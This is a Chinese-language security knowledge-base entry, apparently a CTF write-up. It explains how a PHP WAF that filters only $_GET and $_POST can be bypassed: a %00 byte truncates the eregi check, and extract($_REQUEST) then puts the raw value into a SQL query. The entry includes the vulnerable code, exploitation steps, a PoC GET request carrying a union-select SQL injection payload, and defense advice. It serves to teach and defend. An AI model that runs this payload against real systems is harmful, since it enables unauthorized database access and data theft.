---
id: web-php-extract-request-superglobal-copy-eregi-null-truncate-sqli
title: WAF 只原地过滤 $_GET/$_POST（$_REQUEST 是副本不受影响，REQUEST_URI 回写仅 addslashes+htmlspecialchars）：eregi 黑名单用 %00 截断避免 exit，extract($_REQUEST) 还原恶意 message_id 完成 SQL 注入
type: scenario
domain: web
path: web/php
technique: extract-request-superglobal-copy-eregi-null-truncate-sqli
tags:
- php
- waf-bypass
- sqli
- superglobal
- extract
- eregi
- null-byte
- request-uri
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T03:34:44+08:00'
  notes: 已对照原文及图片核对（content.php extract、waf.php GPC/REQUEST 循环、filtering eregi 与 safe_str、回写代码、PoC）；未实测
url: /docs/web/php/web-php-extract-request-superglobal-copy-eregi-null-truncate-sqli/
draft: false
kb_aliases:
- $_REQUEST 副本绕过过滤
- extract($_REQUEST) 变量覆盖 SQL 注入
- eregi %00 截断绕过
- REQUEST_URI 回写 还原参数
- eregi 空字节截断 黑名单
- 过滤 $_GET 业务读 $_REQUEST 错位
---

## 一句话结论

业务入口先 `include` 全局 WAF 再 `extract($_REQUEST)`，把 `$_REQUEST['message_id']` 注册为同名变量 `$message_id` 直接拼进 `select * from test.content where id=$message_id`；WAF 的 `filtering()`（`eregi` 关键字黑名单逗号命中即 `exit()` + 循环 `str_replace` 删 `select/union` 等）只对 `$_GET`、`$_POST` **原地**改写，`$_REQUEST` 是请求开始时从 GPC 拷贝出的独立数组（修改 `$_GET`/`$_POST` 不会影响它，WAF 里对 `$_REQUEST` 的循环还是什么都不做的空操作，`REQUEST_URI` 回写循环也只施加 `dhtmlspecialchars(addslashes())`），所以 `$_REQUEST['message_id']` 保持原始 payload；攻击者只需在 `/*` 后塞一个 `%00` 让 PHP 5 的 `eregi` 在 NUL 处截断黑名单匹配、避免过滤函数提前 `exit()`，请求就能活到 `extract($_REQUEST)`，得到 `message_id=-1/*%00*/union/**/select/**/1,flag,3,4/**/from/**/flag` 的 SQL 注入。

## 原理

- **入口（content.php）**：
  ```php
  include './global.php';            // 引入 config.php / function.php / waf.php
  extract($_REQUEST);
  $sql = "select * from test.content where id=$message_id";
  $arr = select($sql);
  ```
  `extract($_REQUEST)` 把超全局里的每个键注册为同名变量：`$_REQUEST['message_id']` 即 `$message_id`，直接拼进 SQL —— 变量覆盖 + 注入。
- **WAF（waf.php + function.php）**：
  ```php
  foreach ($_GET  as $key => $value) { if ($key != "username" && strstr($key, "password") == false) $_GET[$key]  = filtering($value); }
  foreach ($_POST as $key => $value) { if ($key != "username" && strstr($key, "password") == false) $_POST[$key] = filtering($value); }
  foreach ($_REQUEST as $key => $value) { if ($key != "username" && strstr($key, "password") == false) $_REQUEST[$key] = ($value); }  // 空操作，未过滤
  // ……另有从 REQUEST_URI 原串回写 $_REQUEST 的循环：
  $request_uri = explode("?", $_SERVER['REQUEST_URI']);
  if (isset($request_uri[1])) {
      $rewrite_url = explode("&", $request_uri[1]);
      foreach ($rewrite_url as $key => $value) {
          $_value = explode("=", $value);
          if (isset($_value[1])) { $_REQUEST[$_value[0]] = dhtmlspecialchars(addslashes($_value[1])); }
      }
  }
  // 之后
  foreach ($_POST as $key => $value)   { $_POST[$key] = safe_str($value);   $_GET[$key] = dhtmlspecialchars($value); }
  foreach ($_COOKIE as $key => $value) { $_COOKIE[$key] = safe_str($value); $_GET[$key] = dhtmlspecialchars($value); }
  ```
  ```php
  // function.php
  function filtering($str) {
      $check = eregi('select|insert|update|delete|\'|\/\*|\*|\.\.\/|\.\.\/|union|into|load_file|outfile', $str);
      if ($check) { echo "非法字符!!!"; exit(); }
      $newstr = "";
      while ($newstr != $str) {
          $newstr = $str;
          $str = str_replace("script", "", $str);
          $str = str_replace("execute", "", $str);
          $str = str_replace("update", "", $str);
          $str = str_replace("master", "", $str);
          $str = str_replace("truncate", "", $str);
          $str = str_replace("declare", "", $str);
          $str = str_replace("select", "", $str);
          $str = str_replace("create", "", $str);
          $str = str_replace("delete", "", $str);
          $str = str_replace("insert", "", $str);
          $str = str_replace("\\'", "", $str);
      }
      return $str;
  }
  ```
  `safe_str()` 只在 `!get_magic_quotes_gpc()` 时做 `addslashes()`；`dhtmlspecialchars()` 只替换 `& " < > ( )`。
- **为什么能绕过**：
  1. **超全局是副本**：`$_REQUEST` 由 PHP 在请求开始时从 `$_GET/$_POST/$_COOKIE`（按 `request_order`/`variables_order`）拷贝合并，之后对 `$_GET`/`$_POST` 数组元素的改写**不会**同步到 `$_REQUEST`。WAF 的 `foreach ($_REQUEST ...) { $_REQUEST[$key] = ($value); }` 用括号包原值，等于没过滤；`$_REQUEST['message_id']` 从未经过 `filtering()`。
  2. **REQUEST_URI 回写只做弱清洗**：waf.php 中从 `$_SERVER['REQUEST_URI']` 原串取值的循环把 `$_REQUEST[原参数名]` 赋为 `dhtmlspecialchars(addslashes($value))` —— 只替换 `& " < > ( )`、只转义引号/反斜杠/NUL，不含这些字符的 SQLi payload 被原样"还原"进 `$_REQUEST`。
  3. **`eregi` 的 `%00` 截断**：若直接传含 `union`/`select` 的 payload，`filtering()` 的 `eregi` 会命中并在 `$_GET` 阶段 `exit()`，请求到不了 content.php。payload 写作 `-1/*%00*/union/**/select/**/1,flag,3,4/**/from/**/flag`：`%00` URL 解码为 NUL 字节，PHP 5.2 的 `eregi`（POSIX 正则）把 subject 当 C 字符串，在 NUL 处截断，只看得到 `-1/*` → 不匹配黑名单 → 不退出。其后的 `str_replace` 循环确实会把这份 `$_GET['message_id']` 里的 `select` 删掉（循环替换"无法绕过"），但被删的只是 `$_GET`，业务真正用的是保留了原值的 `$_REQUEST`。
  4. `extract($_REQUEST)` 把原始 payload 赋给 `$message_id`：`select * from test.content where id=-1/*<NUL>*/union/**/select/**/1,flag,3,4/**/from/**/flag`，MySQL 把 `/*…*/` 当注释、执行 union 查询带出目标列。
- **POST 同样可行**：`$_POST` 先过 `filtering()` 再过 `safe_str()`（`addslashes`），payload 不含引号不受 addslashes 影响；`$_REQUEST` 同样保留原始值。GET 场景额外有 `REQUEST_URI` 回写把 `$_REQUEST['message_id']` 写成原串值。
- **边界细节**：`dhtmlspecialchars` 会把 `(` `)` 换成全角 `（` `）`，所以 payload 不能含括号（不能用函数/子查询，union select 数字列表可用）；`addslashes` 会转义引号，因此做不了字符型注入。

## 触发条件

- PHP 5 时代环境：`eregi` 可用且存在空字节截断行为（`eregi` 在 PHP 5.3 弃用、5.4 移除，`%00` 截断依赖 PHP 5.2 语义）。
- 业务用 `extract($_REQUEST)`（或直接读 `$_REQUEST`）取值并拼进 SQL。
- 过滤只作用于 `$_GET`/`$_POST`（或只改副本）；`$_REQUEST` 未被同等过滤；即便存在 `REQUEST_URI` 回写 `$_REQUEST` 的代码，其清洗（`dhtmlspecialchars`+`addslashes`）也不改变 payload（无引号、无 `& " < > ( )`）。
- `filtering()` 的 `eregi` 黑名单在命中时直接 `exit()`，需要 `%00` 截断使匹配不发生；MySQL 默认允许 `/**/` 注释与 union。

## 利用步骤

1. 审 WAF：确认 `filtering()` 只改 `$_GET`/`$_POST`，`$_REQUEST` 未被处理（空操作循环或仅弱清洗）；业务 `extract($_REQUEST)` 后拼接 SQL。
2. 构造 payload：在 `/*` 后插入 `%00` 使 `eregi` 只看到无害前缀，关键字间用 `/**/`：`message_id=-1/*%00*/union/**/select/**/1,flag,3,4/**/from/**/flag`。
3. 用 GET 或 POST 提交到业务页面。
4. 页面回显 union 行（目标列内容）。

## PoC

```text
GET /content.php?message_id=0/*%00*/union/**/select/**/1,flag,3,4/**/from/**/flag HTTP/1.1
Host: <target>
```

说明：`0/*%00*/` 让 `eregi` 截断在 NUL、只检查 `0/*`；`/*…*/` 在 MySQL 中是注释；`union/**/select/**/1,flag,3,4/**/from/**/flag` 带出 flag 列。`message_id=-1` 开头同样可用。POST 提交同一 payload 亦可（`safe_str` 的 addslashes 不影响无引号 payload）。

## 变体与关联

- 同应用的另一种解法（Cookie 通道）：[[web-php-cookie-channel-unfiltered-waf-extract-request-sqli]] —— WAF 完全没对 `$_COOKIE` 调 `filtering()`，Cookie 里直接传 `union select` 连 `eregi` 都不用绕。
- 关联：[[web-php-deserialization-extract-overwrite-gate-undefined-global-null-compare]]、[[web-php-var-overwrite-superglobal-key-cookie-isset-globals-bypass]]（extract / 超全局变量覆盖的其他场景）、[[web-php-request-order-post-shadow-request-filter-get-bypass]]（`$_REQUEST` 与 `$_GET` 读取错位）。
- 变体：`%00` 放在 `/*` 之后是让 `eregi` 只看到合法前缀；其它 `ereg`/`eregi` 正则黑名单同样可试 NUL 截断（仅 PHP 5.2 时代）；PHP 5.3+ 需换其他绕过（如数组参数、编码）。
- 变体：若业务直接读 `$_GET`/`$_POST` 而非 `$_REQUEST`，则 `filtering()` 生效，本绕过不成立；若 `extract()` 带 `EXTR_SKIP`/`EXTR_PREFIX_*` 或变量已预定义，变量覆盖也不成立。
- 边界：`(` `)` 被 `dhtmlspecialchars` 换全角、引号被 `addslashes` 转义，payload 只能是数字型 union；`REQUEST_URI` 回写循环对 POST 的 body 参数不生效（它只解析 query），POST 场景依赖的纯粹是 `$_REQUEST` 副本语义。

## 检测与防御

- 检测：请求参数值含 `%00`/NUL 字节、`/*` 后紧跟 NUL、`/**/` 分隔的 SQL 关键字；WAF 记录"过滤函数已改写 $_GET 但业务响应仍执行了被删关键字"的异常。
- 防御：不要用 `eregi`/`ereg`（改用 `preg_*`，新版 PHP 已移除）；过滤必须作用于业务真正读取的来源并统一（统一用 `$_GET`/`$_POST`，禁用 `$_REQUEST`）；过滤后不得再从原始 `REQUEST_URI` 回写超全局；禁止 `extract($_REQUEST)`；参数化查询（预处理语句）兜底；审计重点 grep `extract($_REQUEST)` 与 `REQUEST_URI` 回写代码。
